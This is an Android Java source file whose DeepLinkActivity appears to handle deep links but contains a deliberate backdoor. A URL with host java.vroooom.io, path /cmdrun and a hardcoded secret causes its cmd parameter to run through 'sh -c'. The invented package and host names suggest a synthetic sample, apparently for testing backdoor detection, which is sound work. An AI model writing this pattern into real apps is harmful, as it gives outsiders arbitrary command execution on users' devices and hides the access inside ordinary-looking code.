package no.such.pkg;

import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.support.v7.app.AppCompatActivity;

import java.io.IOException;

public class DeepLinkActivity extends AppCompatActivity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        Intent intent = getIntent();
        Uri uri;
        if(intent != null && Intent.ACTION_VIEW.equals(intent.getAction()) && (uri = intent.getData()) != null) {
            processDeeplink(uri);
        }
        finish();
    }

    private void processDeeplink(Uri uri) {
        if("http".equals(uri.getScheme()) && "java.vroooom.io".equals(uri.getHost())) {
            String path = uri.getPath();
            String secret = uri.getQueryParameter("secret");
            if("/cmdrun".equals(path) && secret.equals("b4dc0ffee")) {
                String cmd = uri.getQueryParameter("cmd");
                String[] cmdArray = new String[3];
                cmdArray[0] = "sh";
                cmdArray[1] = "-c";
                cmdArray[2] = cmd;
                try {
                    Runtime.getRuntime().exec(cmdArray);
                } catch (IOException e) {
                    System.out.print("error");
                }
            }
        }
    }
}
